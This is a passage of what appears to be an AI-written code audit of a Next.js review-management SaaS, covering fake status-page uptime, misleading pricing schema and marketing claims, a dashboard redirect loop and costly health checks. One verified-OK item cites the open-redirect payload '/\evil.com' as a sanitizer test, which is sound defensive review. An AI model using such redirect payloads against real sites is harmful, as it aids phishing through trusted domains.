- app/onboarding/\_components/sync-progress-display.tsx — 235 lines — read fully
- app/onboarding/\_components/use-onboarding-actions.ts — 151 lines — read fully
- app/onboarding/\_components/use-onboarding-guard.ts — 96 lines — read fully
- app/onboarding/\_components/use-onboarding-sync.ts — 396 lines — read fully
- app/onboarding/\_components/use-onboarding-terminal.ts — 51 lines — read fully
- app/onboarding/\_components/welcome-screen.tsx — 119 lines — read fully
- app/onboarding/constants.ts — 59 lines — read fully
- app/onboarding/onboarding-client.tsx — 226 lines — read fully
- app/onboarding/page.tsx — 45 lines — read fully
- app/onboarding/types.ts — 56 lines — read fully

## DATA · Could not verify

- Real row counts in `location_performance_cache` (T1-DATA-2): no live DB query was run.
- Whether a Stripe trial exists (T1-DATA-7): checkout/price config was not inspected beyond lib/config and lib/billing/subscription-sync.ts.
- The OAuth callback route (`/auth/callback`: state signature and nonce comparison) is outside this part. Only the initiation side (`signInWithGoogleAction`) was traced.
- RLS policies on `profiles`/`google_accounts` for the browser-client reads in use-onboarding-guard.ts were not inspected (they are reads of the user's own rows).
- Nothing was reproduced in a running app; all findings come from reading the code and tracing callers.

# Part PUB

# PUB — public marketing, tools, auth and preview pages (commit cfb4b8e6)

## PUB · Findings

#### T1-PUB-1 · medium · Status page shows made-up uptime history and incidents, and can say "All Systems Operational" when the check failed

- File: app/status/\_components/service-row.tsx:23-60,79; app/status/status-content.tsx:104-121,143,149-162,246-262
- Evidence:
  - `generateUptimeBars()` builds the "90 days ago → Today" bars from `Math.random()` (`if (rand > 0.99) bars.push("degraded")`). It runs again on every render, so the "history" changes with every 60 s poll. No real uptime data exists anywhere.
  - `incidentDays` is hardcoded: today `t("no_incidents_today")`, plus two more days of `t("no_incidents")`, whatever the live status is (even when it is `down`).
  - `fetchStatus` only handles `result.success && result.data`. If `getHealthStatusAction` returns `{success:false}` (createPublicAction catches a throw, e.g. from `createClient()`, lib/safe-action.ts:245-273), `healthData` stays `null`. The page then falls back to `overallStatus = "operational"` (line 143) and draws all six services as `status="operational"` (lines 255-262). Only a thrown exception reaches the "degraded" fallback.
  - The real check (app/actions/search.ts:254-289) only runs `SELECT 1` against the DB. Web app, API, auth, jobs and storage are never checked, yet they show in the fallback list.
  - The page is in the sitemap (app/sitemap.ts:33), and `seo.status_description` reads "Check the real-time operational status and uptime…".
- Impact: Every visitor sees an invented uptime record and incident log on a public, indexed page. AGENTS.md §5 says "No invented claims on the site (numbers…)". In a real outage the page can still read "All Systems Operational".
- Fix: Delete `generateUptimeBars` and the bars, or feed real history. Delete the hardcoded incident list, or source it from a real incident store. In `fetchStatus`, treat `!result.success` like the catch branch (fallback + `fetchError`). Show only the services that are really checked (currently "Database"), or add real checks. Tone down `status_description`.
- Confidence: confirmed

#### T1-PUB-2 · medium · Pricing JSON-LD does not match real prices and the visible page

- File: app/pricing/page.tsx:56-102
- Evidence: Pro Offer `price: "19"`, `description: "Everything, unlimited, $19 per location per month"`. The real prices are $19 for the first location and $12 for each additional one (lib/config/subscription-plans.ts:76-81; visible card pro-plan-card.tsx:82-85; FAQ a4). "Unlimited" is not true either: Pro `aiReportsPerMonth: 30`, `apiAccess:false`, `whiteLabel:false` (subscription-plans.ts:188,134-135). The Agency Offer has `price: "0", priceCurrency: "USD"`, which tells search engines Agency is free, while the page shows "Custom". All Offer names and descriptions are English even on the `ar` page (`inLanguage: locale`).
- Impact: Structured data contradicts the visible pricing, and Google can show "$0" for Agency. It goes against Google's rule that structured data must match visible content, and against the no-invented-claims rule.
- Fix: Pro: `price: "19"` with a description "From $19/month for the first location, $12/month per additional location", or a `UnitPriceSpecification`. Remove "unlimited". Agency: drop `price`, or use `priceSpecification` with no price and the description "Custom pricing". Build names and descriptions from the `pricing_page` translations so the Arabic page is in Arabic.
- Confidence: confirmed

#### T1-PUB-3 · medium · Marketing copy promises things the product or plans do not have

- File: messages/en.json + ar.json (shown by app/pricing/pricing-content.tsx:255-258, app/pricing/page.tsx:46-54 FAQ schema, app/faq/page.tsx:37-54, app/features/features-content.tsx:47-53,118,203, app/pricing/\_components/pricing-content/pro-plan-card.tsx:67-69)
- Evidence:
  - `pricing_page.faq_a3` / `faq_page.g3_a6`: "No contracts! All plans are month-to-month." But a yearly plan is sold (interval toggle, `PRO_PRICING.firstLocationYearly`, `createCheckoutSession` `interval: "year"`). This text is also emitted in the FAQPage JSON-LD.
  - `faq_page.g3_a3` (en and ar): Agency "includes white-label reports and API access". Pricing marks both "Coming soon" (pricing-content.tsx:135-140, comparison-table.tsx:80-85). The compare pages say API "Coming soon". This FAQ is also in the FAQPage schema.
  - `features.main_multiloc_b4`: "Role-based access", with no "coming soon" label. No team or roles feature exists: `maxTeamMembers` is not read anywhere except the plan config and an AI prompt (grep), and the Pro "Up to 3 team members" line is itself marked `comingSoon`.
  - `features.cta_trial` "Start Free Trial" (hero and CTA): there is no trial. It is a free plan.
  - `pricing_page.most_popular` "Most Popular" / "الأكثر رواجًا" badge on Pro: a popularity claim with no data behind it (AGENTS.md: no invented badges).
  - Smaller items: `features.add_review_desc` "Get instant alerts for new … reviews", but Free syncs every 24 h and Pro hourly (subscription-plans.ts:154,191). `pricing_page.highlight_monitoring_title` says "24/7 Monitoring".
- Impact: Visitors and Google's rich results get wrong promises about contracts, Agency features, team roles and a trial. Some of it is billing-relevant (yearly commitment).
- Fix: Rewrite faq_a3/g3_a6 to "Monthly plans can be cancelled anytime; yearly plans are paid for the year". Mark white-label and API as "coming soon" in g3_a3. Remove "Role-based access" or label it coming soon. Change "Start Free Trial" to "Start free". Drop "Most Popular" unless there is data (owner decision). Replace "instant" with "new reviews synced hourly on Pro, daily on Free". Update ar.json in the same pass.
- Confidence: confirmed (copy and plan config read). Whether "Most Popular" is backed by data needs owner confirmation.

#### T1-PUB-4 · medium · Competitor feature and price claims are hardcoded with no source or date

- File: app/compare/comparisons.ts:80-94,144-146,181-192,195,255-260,276-290,314; app/alternatives/alternatives.ts:68,84,119-120,137,172 (and the matching Arabic blocks)
- Evidence: Hard claims about named competitors: "BrightLocal does not offer AI-generated review responses" (alternatives.ts:84; comparisons.ts:146,195), Birdeye "Rank Tracking: no" (comparisons.ts:258), Birdeye "typically starting around $299/month per location with annual contracts required" (comparisons.ts:290), Localo "From $29/mo … 7-day free trial", BrightLocal "$39/$49/$59". None of these has a source or an "as of" date, and all of them appear in FAQPage JSON-LD on /compare/\*. Separate bug: the Localo row "Multi-Platform Support" has competitor = "Google Business Profile only", which means "no" but renders as plain text (comparisons.ts:55-59).
- Impact: Claims about competitors that are stale or wrong are a legal and reputation risk, and they break the no-invented-claims rule. They are published in rich-result markup.
- Fix: Check each competitor claim against the competitor's live pricing and feature pages and add "as of <month year>" in the visible copy. Remove absolute negatives ("does not offer AI…") unless confirmed. Set the Localo multi-platform cell to `"no"`.
- Confidence: needs verification. One web search did not settle whether BrightLocal has AI review replies. Checking each vendor's current pricing and feature page is what would prove or refute these.

#### T1-PUB-5 · medium · The "AI" review reply generator is a fixed template engine, and the Arabic mode is never personalized

- File: app/tools/review-generator/\_components/response-templates.ts:198-238, keyword-map.ts:3-135; marketing copy in lib/review-generator-ui.ts:68-88,150-166 and messages `seo.tools_review_generator_title` "Free AI Review Response Generator"
- Evidence: `generateResponses` picks from three hardcoded strings per tone and sentiment and fills in a business name and keyword phrase. No model call is made. The page title, schema name (review-generator/page.tsx:47) and Arabic title ("…بالذكاء الاصطناعي") call it AI. Meanwhile lib/tools-ui.ts:44 says "no AI API needed" and the FAQ says "generated entirely in the browser". `detectKeywords` only matches English words (`"food"`, `"service"`…), so Arabic review text always returns `["experience"]`, and the Arabic output ignores what the review says. The templates also put commitments in the business's mouth ("We have escalated your concerns internally", "We are reviewing our processes").
- Impact: A misleading product claim on an indexed landing page, and generic Arabic replies on a tool sold as bilingual.
- Fix: Drop "AI" from the title, H1 and schema of this tool (keep "Free review reply templates"), or move it to the real AI path behind rate limiting. Add Arabic keyword lists to `KEYWORD_MAP`. Remove the escalation and process-review claims from the templates.
- Confidence: confirmed

#### T1-PUB-6 · low · Auth pages are indexable, and the robots.txt rules do not match their URLs

- File: app/login/page.tsx:7-13, app/signup/page.tsx:7-13, app/forgot-password/page.tsx:7-13, app/reset-password/page.tsx:7-13; app/robots.ts:14-17; app/layout.tsx:60-70
- Evidence: None of the four pages sets `robots`, so they inherit the root `robots: { index: true, follow: true }`. robots.txt disallows `"/login/"`, `"/signup/"`, `"/reset-password/"` and `"/forgot-password/"` with a trailing slash. These prefixes do not match `/login`, `/signup` and so on (no `trailingSlash` in next.config). Disallow does not stop indexing anyway. No canonical is set either.
- Impact: Login and reset-password pages can show up in Google. Minor SEO waste and clutter.
- Fix: Add `robots: { index: false, follow: false }` to each of the four `generateMetadata` functions. Change the robots.ts entries to `/login`, `/signup`, `/reset-password`, `/forgot-password` (no trailing slash), and the same for `/dashboard`, `/onboarding` and `/preview`.
- Confidence: confirmed

#### T1-PUB-7 · low · /preview is labelled "owner" but any signed-in user can open it, and the tool is stale

- File: app/preview/design/page.tsx:6-15, app/preview/design/kit/page.tsx:12-16, app/preview/design/\_components/preview-options.ts:10-15; lib/supabase/route-access.ts:5; app/layout.tsx:132-142
- Evidence: The comment reads "Hidden owner page … (signed-in only, not indexed)". The only gate is `isPrivatePath` (any logged-in user). There is no `isOwnerEmail` check (lib/config/owner.ts:6-14). The root `<html data-theme="glass">` and the pre-paint script only map `paper|night`, so the "Current" and "Glass" options render the same page. All UI strings are hardcoded English (not next-intl).
- Impact: Little risk, since it only shows the user's own data and static samples. It is still an internal tool exposed to customers, and its comparison is wrong.
- Fix: Gate both pages with `isOwnerEmail(user.email)` → `notFound()`, or delete `app/preview/` now that the theme choice is made (AGENTS.md §3: delete what is unused).
- Confidence: confirmed

#### T1-PUB-8 · low · Status page dates cause a hydration mismatch

- File: app/status/status-content.tsx:145-162,276-293
- Evidence: The incidents block is not gated by `loading`, so it renders during SSR. It uses `Date.now()` and `toLocaleDateString(bcp47Locale, …)` with no `timeZone`. The server (UTC) and a Dubai browser (UTC+4) produce different dates between 20:00 and 24:00 UTC, which triggers a React hydration error and a client re-render.
- Impact: Console hydration errors every evening (Dubai time) and a flash of the wrong date.
- Fix: Remove the block (see T1-PUB-1), or render the dates only after mount, or pass `timeZone: "Asia/Dubai"`.
- Confidence: confirmed by reading. The runtime error itself was not reproduced.

#### T1-PUB-9 · low · The public pricing page runs per-user auth and DB work on every request

- File: app/pricing/page.tsx:42-43; app/data/subscription.ts:160-167
- Evidence: `getEntitlements()` → `getCachedAuth()` (Supabase `getUser`, a network round trip that lib/supabase/middleware.ts:159-166 calls "the single most expensive thing on the request" and deliberately skips for public pages). Signed-in users then also get a usage-count DB query. All of this is only to swap one button (`hasPaidPlan`).
- Impact: The most commercial indexed page becomes fully dynamic and slower (TTFB and CWV), with no static or ISR caching.
- Fix: Keep the page static. Decide `hasPaidPlan` on the client (a small server action or `/api` call after mount), or always show "Subscribe" and let `createCheckoutSession` return the existing "already have an active subscription" message (it already blocks duplicates, app/actions/stripe.ts:120-143).
- Confidence: confirmed (code path). The latency was not measured.

#### T1-PUB-10 · low · JSON-LD `publisher.url` points at the tool page instead of the organization

- File: app/tools/page.tsx:87-91; app/tools/gbp-audit/page.tsx:59-63; app/tools/review-generator/page.tsx:57-61; app/tools/seo-checklist/page.tsx:53-57
- Evidence: `publisher: { "@type": "Organization", name: "NNH AI Studio", url: alternates.canonical }`, where the canonical is the page URL (e.g. https://nnh.ae/tools/gbp-audit).
- Impact: Muddles entity identity for search and AI engines. Each tool page claims a different URL for the organization.
- Fix: Use `url: SITE_BASE_URL` (or an `@id` such as `https://nnh.ae/#org` shared with the home `@graph`).
- Confidence: confirmed

#### T1-PUB-11 · low · Public health action polled every 60 s per tab with no rate limit

- File: app/status/status-content.tsx:104-140; app/actions/search.ts:254-289
- Evidence: An unauthenticated server action. Each call creates a Supabase server client and runs `db.execute("SELECT 1")`, and it returns `latency` (DB round-trip ms), which the page shows as the service response time. There is no `checkRateLimitByKey`, unlike `sendContactMessageAction`.
- Impact: Cheap, but it is a public DB-touching endpoint anyone can loop. It also exposes DB latency (minor info leak).
- Fix: Cache the result for about 30 s (module-level memo or `"use cache"` with a short revalidate), or add the "public" rate-limit bucket. Drop `latency` from the public response.
- Confidence: confirmed

#### T1-PUB-12 · info · Dead code and unused data

- File / evidence:
  - app/tools/page.tsx:24-49: `title`, `description` and `badge` are placeholders that `copy.tools[index]` always overwrites. The English titles are dead. `available` is always true, so the `<div className="opacity-60">` branch (lines 147-149) never runs.
  - app/compare/comparisons.ts: `metaDescription` and `competitorUrl` are never read (grep). Same for app/alternatives/alternatives.ts `metaTitle`, `metaDescription` and `toolUrl`.
  - messages `seo.alternatives_title` / `seo.alternatives_description` are unused (no /alternatives index page exists).
  - app/changelog/changelog.css is a comment-only file imported by the page.
  - app/status/\_components/service-row.tsx: the `expanded`, `onToggle` and `hasChildren` props are never passed.
  - `FeatureRating = "yes" | … | string` collapses to `string`, so the type gives no safety.
- Fix: Delete them (AGENTS.md §3).
- Confidence: confirmed

#### T1-PUB-13 · info · Page copy kept outside next-intl, and the item count is wrong

- File: lib/tools-ui.ts, lib/review-generator-ui.ts, lib/seo-checklist-ui.ts, lib/gbp-audit-ui.ts, lib/compare-ui.ts, lib/alternatives-ui.ts, app/compare/comparisons.ts, app/alternatives/alternatives.ts; app/pricing/page.tsx:71-98; app/blog/[slug]/page.tsx:37
- Evidence: User-visible copy for tools, compare, alternatives and blog lives in TS objects with `en`/`ar` branches, not in messages/\*.json (AGENTS.md §7). The SEO checklist claims "50+ items" / "أكثر من 50 عنصرًا" (lib/seo-checklist-ui.ts:50,107), but `TOTAL_ITEMS` is exactly 50 (counted with tsx: 6 categories, 50 items, the same ids in en and ar).
- Fix: Move the copy into messages over time. Change "50+" to "50".
- Confidence: confirmed

#### T1-PUB-14 · info · RTL, accessibility and duplication

- File / evidence: physical direction classes in RTL pages: review-generator-input-form.tsx:119 `mr-2`, star-rating.tsx:50 `ml-3`, tone-selector.tsx:35 `text-left`, progress-card.tsx:65,74 `mr-1.5`, category-card.tsx:61 and checklist-item.tsx:50 `text-left`. `<Link><Button>` nests interactive elements (a button inside an anchor) in review-generator-cta-card.tsx:31-41 and seo-checklist-cta-card.tsx:31-41; use `Button asChild`. `<label>` elements with no associated control in star-rating.tsx:27 and tone-selector.tsx:22. The checklist icon buttons have no accessible name (checklist-item.tsx:31-44,63-71; only `title`). app/privacy/privacy-content.tsx and app/terms/terms-content.tsx are about 95% the same component.
- Fix: Use logical classes (`me-*`, `ms-*`, `text-start`), `Button asChild`, `aria-label`s, and `role="radiogroup"` / `aria-labelledby`. Extract one `LegalPage` component.
- Confidence: confirmed

#### T1-PUB-15 · info · Legal pages may be out of date

- File: app/privacy/privacy-content.tsx:97-99, app/terms/terms-content.tsx:105-107 (`legal.last_updated` = "Last updated: January 2025")
- Evidence: The date is far older than features shipped since then (Stripe per-location billing, auto-reply, AI assistant).
- Fix: Owner or legal should review the privacy and terms text and update the date.
- Confidence: needs verification (owner decision on the legal text)

## PUB · Verified OK

- Every indexable public page (about, features, pricing, contact, faq, changelog, blog, blog/[slug], compare, compare/[slug], alternatives/[tool], tools, tools/\*, privacy, terms, status) sets title, description, `alternates` (canonical + ar/en/x-default via `buildAlternates`) and openGraph with locale and alternateLocale. Blog posts without a translation correctly drop hreflang (blog/[slug]/page.tsx:41-46). `metadataBase` is set (app/layout.tsx:39).
- FAQPage JSON-LD on /faq, /pricing, /tools/gbp-audit, /tools/review-generator and /compare/\* is built from the same strings rendered on the page (visible-content match), apart from the claim problems in T1-PUB-3/4.
- /preview/\* is `robots: noindex`, disallowed in robots.txt and behind the login wall (route-access.ts). The `?theme=` script uses a whitelist, so there is no XSS.
- Auth redirect handling: pricing builds `/login?redirect=` via `buildPostLoginPath`. `sanitizeInternalPath` (lib/auth/redirect-utils.ts:10-30) rejects non-`/` and `//` prefixes, and only returns pathname+search+hash of a URL parsed against a fixed base, so `/\evil.com` collapses to `/`. There is no open redirect.
- Pricing auto-checkout (`?plan=`) only calls `createCheckoutSession`, which is `createSafeAction`. Unauthenticated users get the unlocalized `"Unauthorized"` (lib/safe-action.ts:181), so the client's login redirect works. Duplicate subscriptions are blocked server-side by both the DB and a live Stripe check. Quantity is `max(input, ownedLocations, 1)` with Zod `max(100)`.
- Pricing numbers shown ($19 / $12, yearly $190 / $120 = "2 months free"), Free quotas (15 replies, 20 assistant messages, 5 posts, daily sync), Pro hourly sync, and manual-sync cooldowns (6 h Free, 10 min Pro: lib/sync/cooldown.ts:9-10) all match lib/config/subscription-plans.ts.
- Contact form: `sendContactMessageAction` is a `createPublicAction` with a Zod schema (enum subjects, length caps), an IP rate limit (5 per 15 min) and `escapeHtml` on every field. The email goes only to the fixed `support@nnh.ae` with reply-to the sender, so it cannot be used as an open relay.
- GBP audit tool (VenueCheck) calls `/api/places/business-autocomplete` (rate limit "public") and `/api/places/venue-check` (rate limit "strict") (app/api/places/\*/route.ts). Cost is gated. The route internals are outside this part.
- Review generator and SEO checklist run fully client-side (no server or AI cost). The checklist only stores ids in localStorage, with parse errors caught.
- en.json and ar.json have identical key sets for every namespace these pages use (pricing_page, plan, blueprint_sales, home_v3, status, blueprint_info, about, features, legal, contact, faq_page, seo, metadata). No missing Arabic keys.
- No `any`, no `console.log`, and no `dangerouslySetInnerHTML` in any file of this part. JSON-LD goes through the shared `JsonLd` component with static or translated data only.

## PUB · Files reviewed

- app/about/about-content.tsx — 126 lines — read fully
- app/about/page.tsx — 30 lines — read fully
- app/alternatives/[tool]/page.tsx — 210 lines — read fully
- app/alternatives/alternatives.ts — 348 lines — read fully
- app/blog/[slug]/page.tsx — 199 lines — read fully
- app/blog/page.tsx — 89 lines — read fully
- app/changelog/changelog.css — 1 line — read fully
- app/changelog/page.tsx — 43 lines — read fully
- app/compare/[slug]/\_components/feature-cell.tsx — 75 lines — read fully
- app/compare/[slug]/page.tsx — 265 lines — read fully
- app/compare/comparisons.ts — 634 lines — read fully
- app/compare/page.tsx — 124 lines — read fully
- app/contact/contact-agency-fields.tsx — 101 lines — read fully
- app/contact/contact-content.tsx — 133 lines — read fully
- app/contact/contact-form.tsx — 237 lines — read fully
- app/contact/page.tsx — 41 lines — read fully
- app/faq/page.tsx — 80 lines — read fully
- app/features/features-content.tsx — 213 lines — read fully
- app/features/page.tsx — 30 lines — read fully
- app/forgot-password/page.tsx — 21 lines — read fully
- app/login/page.tsx — 21 lines — read fully
- app/preview/design/\_components/preview-options.ts — 46 lines — read fully
- app/preview/design/\_components/scaled-frame.tsx — 41 lines — read fully
- app/preview/design/\_components/theme-preview.tsx — 90 lines — read fully
- app/preview/design/kit/\_components/kit-interactions.tsx — 44 lines — read fully
- app/preview/design/kit/page.tsx — 122 lines — read fully
- app/preview/design/page.tsx — 16 lines — read fully
- app/pricing/\_components/pricing-content/compare-cell-view.tsx — 21 lines — read fully
- app/pricing/\_components/pricing-content/comparison-table.tsx — 98 lines — read fully
- app/pricing/\_components/pricing-content/feature-list.tsx — 44 lines — read fully
- app/pricing/\_components/pricing-content/highlights.ts — 32 lines — read fully
- app/pricing/\_components/pricing-content/interval-toggle.tsx — 41 lines — read fully
- app/pricing/\_components/pricing-content/pricing-content-shared.tsx — 40 lines — read fully
- app/pricing/\_components/pricing-content/pro-plan-card.tsx — 150 lines — read fully
- app/pricing/\_components/pricing-content/simple-plan-card.tsx — 39 lines — read fully
- app/pricing/page.tsx — 113 lines — read fully
- app/pricing/pricing-content.tsx — 278 lines — read fully
- app/privacy/page.tsx — 30 lines — read fully
- app/privacy/privacy-content.tsx — 179 lines — read fully
- app/reset-password/page.tsx — 21 lines — read fully
- app/signup/page.tsx — 21 lines — read fully
- app/status/\_components/service-row.tsx — 134 lines — read fully
- app/status/page.tsx — 30 lines — read fully
- app/status/status-content.tsx — 299 lines — read fully
- app/terms/page.tsx — 30 lines — read fully
- app/terms/terms-content.tsx — 187 lines — read fully
- app/tools/gbp-audit/page.tsx — 107 lines — read fully
- app/tools/page.tsx — 159 lines — read fully
- app/tools/review-generator/\_components/generated-responses.tsx — 101 lines — read fully
- app/tools/review-generator/\_components/keyword-map.ts — 141 lines — read fully
- app/tools/review-generator/\_components/page-variants.ts — 5 lines — read fully
- app/tools/review-generator/\_components/response-templates.ts — 239 lines — read fully
- app/tools/review-generator/\_components/review-generator-cta-card.tsx — 45 lines — read fully
- app/tools/review-generator/\_components/review-generator-hero.tsx — 22 lines — read fully
- app/tools/review-generator/\_components/review-generator-input-form.tsx — 124 lines — read fully
- app/tools/review-generator/\_components/review-generator-trust-signals.tsx — 30 lines — read fully
- app/tools/review-generator/\_components/star-rating.tsx — 56 lines — read fully
- app/tools/review-generator/\_components/tone-selector.tsx — 44 lines — read fully
- app/tools/review-generator/\_components/types.ts — 18 lines — read fully
- app/tools/review-generator/page.tsx — 97 lines — read fully
- app/tools/review-generator/review-generator-client.tsx — 135 lines — read fully
- app/tools/seo-checklist/\_components/category-card.tsx — 133 lines — read fully
- app/tools/seo-checklist/\_components/checklist-categories.ts — 42 lines — read fully
- app/tools/seo-checklist/\_components/checklist-item.tsx — 95 lines — read fully
- app/tools/seo-checklist/\_components/generate-checklist-pdf.ts — 127 lines — read fully
- app/tools/seo-checklist/\_components/progress-card.tsx — 81 lines — read fully
- app/tools/seo-checklist/\_components/reset-confirm-modal.tsx — 62 lines — read fully
- app/tools/seo-checklist/\_components/seo-checklist-cta-card.tsx — 45 lines — read fully
- app/tools/seo-checklist/\_components/seo-checklist-hero.tsx — 28 lines — read fully
- app/tools/seo-checklist/\_components/types.ts — 3 lines — read fully
- app/tools/seo-checklist/\_components/use-checklist-storage.ts — 32 lines — read fully
- app/tools/seo-checklist/page.tsx — 71 lines — read fully
- app/tools/seo-checklist/seo-checklist-client.tsx — 137 lines — read fully

## PUB · Could not verify

- Competitor claims (T1-PUB-4): I did not open each vendor's current pricing and feature pages. One web search on BrightLocal AI replies was inconclusive.
- Whether "Most Popular" (T1-PUB-3) and "Gulf dialects" (faq g1_a4) are backed by data: owner question.
- The AES-256 token-at-rest claim (faq g2_a4): lib/crypto/token-cipher.ts exists, but I did not trace that every token write uses it (the lib/actions parts should cover this).
- The status-page hydration mismatch (T1-PUB-8) and the pricing TTFB cost (T1-PUB-9) come from reading the code; I did not reproduce them in a browser or measure them.
- components/auth/_ forms, components/marketing/hero-v2/venue-check.tsx and app/api/places/_ are outside this part. I only traced them far enough to confirm redirect sanitizing and that rate limiting exists.
- Legal text accuracy (T1-PUB-15): an owner or legal review.

# Part DASH

# DASH: dashboard shell, owner, settings, semantic-search, locations root

Repo: /Users/nabel/.friday/worktrees/nnh-ai-studio-6124192d @ cfb4b8e6. Read-only review.

## DASH · Findings

#### T1-DASH-1 · medium · Missing profile or DB error sends the user into an endless /dashboard ↔ /login redirect loop

- File: app/(dashboard)/layout.tsx:39-50
- Evidence:
  ```ts
  } catch (dbError) { ... redirect("/login?error=database_unavailable"); }
  if (!profile) { ... redirect("/login?error=profile_not_found"); }
  ```
  The user is still signed in at this point (`getCachedAuth()` returned a user at :23). In lib/supabase/middleware.ts:154-155 `/login` is an auth route, and :232-236 sends a signed-in user straight back: `if (user && isAuthRoute && !isGoogleCallback) { url.pathname = "/dashboard"; return NextResponse.redirect(url); }`. `/dashboard` renders this layout again, which redirects to `/login` again, and so on. Nothing reads `error=profile_not_found` or `error=database_unavailable`: grep finds both strings only in this layout.
- Impact: any signed-in user with no `profiles` row (failed signup trigger, half-finished account deletion, manual cleanup) gets ERR_TOO_MANY_REDIRECTS on every dashboard URL and has no way to reach sign-out. During a short DB outage, every dashboard user loops the same way instead of seeing an error page.
- Fix: do not send a signed-in user to `/login`. Either sign them out first (route handler `/auth/signout?error=...`) or render an error/HardRedirect to a page that is not an auth route (for example `/onboarding` to recreate the profile, or a static error page). For the DB error, throw so the error boundary shows "try again".
- Confidence: confirmed by code trace (layout → middleware → layout). I did not reproduce it in a browser.

#### T1-DASH-2 · medium · Support e-mail links go to support@nnh.ai, a domain that refuses mail

- File: app/(dashboard)/dashboard/locations/\_components/location-claim-conflicts-notice.tsx:74; app/(dashboard)/dashboard/locations/\_components/locations-container/locations-empty-state.tsx:40 (also app/onboarding/\_components/use-onboarding-actions.ts:71, outside this part)
- Evidence: `href="mailto:support@nnh.ai?subject=Google Business Profile Issue"`. The rest of the app uses `support@nnh.ae` in 19 places. `dig MX nnh.ai` returns `0 .` (null MX, RFC 7505: the domain accepts no mail). `nnh.ae` has Cloudflare MX records.
- Impact: customers stuck on location-claim conflicts or an empty locations list write to support, and every message bounces. These are the exact users who most need help.
- Fix: change all three to `support@nnh.ae`. Better: one shared constant, also used by the 19 other places.
- Confidence: confirmed (code plus live DNS).

#### T1-DASH-3 · medium · The owner semantic-search page lists every tenant's locations, but every call on them is ownership-checked against the admin, so the tool fails for every location the admin does not own

- File: app/(dashboard)/dashboard/semantic-search/page.tsx:11-53; \_components/semantic-search/use-embedding-stats.ts:28-41,44-86; use-semantic-search.ts:45-79
- Evidence: the page loads `getAllLocationsForAdminAction` (app/actions/owner/all-locations.ts:26-35: every location of every account, no limit). The selected id then goes to `getEmbeddingStatsAction` (app/actions/embeddings.ts:484 `ctx.helpers.verifyLocationOwnership(locationId)`) and to `/api/semantic-search`. That route calls `semanticSearchReviewsAction` / `generate*EmbeddingsAction`, which also check ownership (embeddings.ts:232). `verifyLocationOwnership` (lib/safe-action.ts:83-101) requires the location's account to belong to the caller. Stats errors are only logged (use-embedding-stats.ts:39-41), so the stats card stays empty with no message. Search and generate show "Unauthorized"-type toasts.
- Impact: for an owner-only tool the result is a dropdown of all customers' locations where only the owner's own locations work. Tenant isolation holds; the problem is a broken feature. The admin action also has no limit and returns every location in the system.
- Fix: decide what the tool is for. If it is admin-wide, add owner-only server paths that skip the per-user ownership check after `isOwnerEmail`. If not, list only the admin's own locations. Add `.limit()` / pagination to `getAllLocationsForAdminAction`.
- Confidence: confirmed by code trace. Not exercised live.

#### T1-DASH-4 · medium · The location cards fire one Google Performance API call per card on mount, with no limit or batching (up to 100 at once)

- File: app/(dashboard)/dashboard/locations/\_components/command-center-card/use-performance-refresh.ts:21-40; command-center-card.tsx:36-41; locations-container.tsx:60 (page size up to 100 via pagination.tsx:74-77)
- Evidence: each `CommandCenterCard` runs `getLocationCardPerformance({ locationId })` whenever its cached summary is missing or `isStale` (cache older than a day). The action (app/actions/insights.ts:378-414) calls `getPerformanceComparison` for two date ranges, with no rate limit. With "100 per page", the first visit of the day starts up to 100 parallel server actions, each calling Google.
- Impact: agency users with many locations burn Google Business Profile Performance quota (per project, shared by all tenants) in bursts and slow the page. A 429 from Google then hits other customers' syncs.
- Fix: refresh stale summaries server-side in one batched job (Inngest) or one action that takes the visible ids with bounded concurrency (3-5). Alternatively, limit client fetches to visible cards with a small concurrency queue.
- Confidence: confirmed in code. Google's exact quota impact not measured.

#### T1-DASH-5 · medium · The owner health "Full Check" runs `npx tsc` and ESLint on the production server

- File: app/(dashboard)/dashboard/owner/health/page.tsx:60-86 (UI); root cause in app/actions/owner/owner-health.ts:114-116 (`runCommand("npx tsc --noEmit 2>&1", 60000)`) and checkESLint (another part)
- Evidence: `runSystemHealthAction({ skipBuild: true })` still runs `checkTypeScript()` and `checkESLint()` (owner-health.ts:445-449) on the web server that serves customers.
- Impact: one click pins CPU and memory on the production instance for up to about 2 minutes (two 60 s commands), which can slow or time out requests for all users. In a production image without dev dependencies or sources, it also reports false failures.
- Fix: remove TypeScript/ESLint/build from the runtime health check (they belong in CI). Keep only the connection checks. The page then needs only the Quick Check.
- Confidence: needs verification of the production image (does the Railway container ship TypeScript and the sources?). The command execution itself is confirmed in code.

#### T1-DASH-6 · low · The integrations page makes paid Gemini and Claude calls every 60 s while open, and every owner landing on /dashboard/owner makes them too

- File: app/(dashboard)/dashboard/owner/integrations/\_components/use-integrations-check.ts:43-51; app/(dashboard)/dashboard/owner/page.tsx:14-18; app/(dashboard)/dashboard/page.tsx:11-13
- Evidence: `setInterval(() => void runCheck(), 60000)` → `checkIntegrationsAction` → `checkGemini()` / `checkAnthropic()`, each a real `generateText({ prompt: "OK" })` (owner-health.ts:639-643, 680-684). The interval has no in-flight guard and no `document.visibilityState` check, so it keeps running in a background tab and calls can overlap if a check takes longer than 60 s. The owner's default landing (`/dashboard` → `/dashboard/owner`) also runs the same check server-side on every visit.
- Impact: small but endless AI spend (about 2,880 paid calls a day per open tab), plus noise in provider usage metrics.
- Fix: drop the auto-refresh (manual refresh only), or check AI providers with a free endpoint (list models) instead of a generation. Skip while `document.hidden`, and keep an in-flight ref.
- Confidence: confirmed.

#### T1-DASH-7 · low · "Connect a different account" on the empty locations state disconnects all of the user's Google accounts with one click, ignores the result, and has no confirmation

- File: app/(dashboard)/dashboard/locations/\_components/locations-container/locations-empty-state.tsx:27-35
- Evidence: `await disconnectGoogleAction(); window.location.href = "/onboarding";`. With no `accountId`, the action disconnects every account of the user (app/actions/auth.ts:396-424, "Without: every account of the user"). `createSafeAction` returns `{ success:false }` rather than throwing, so a failure still navigates to /onboarding. `isDisconnecting` is never passed to `EmptyLocationsState` (components/locations/empty-state.tsx:99-100), so there is no spinner and a double click is possible.
- Impact: a user with several Google logins but no imported locations loses every connection (tokens cleared) after one click, and a failed disconnect looks like a success.
- Fix: check `result.success` and toast on failure. Add a confirm dialog naming what will be disconnected. Pass a pending flag.
- Confidence: confirmed in code.

#### T1-DASH-8 · low · The Google Maps script loader leaks an endless 100 ms interval and has no effect cleanup

- File: app/(dashboard)/dashboard/locations/\_components/locations-map/use-map-script.ts:76-92
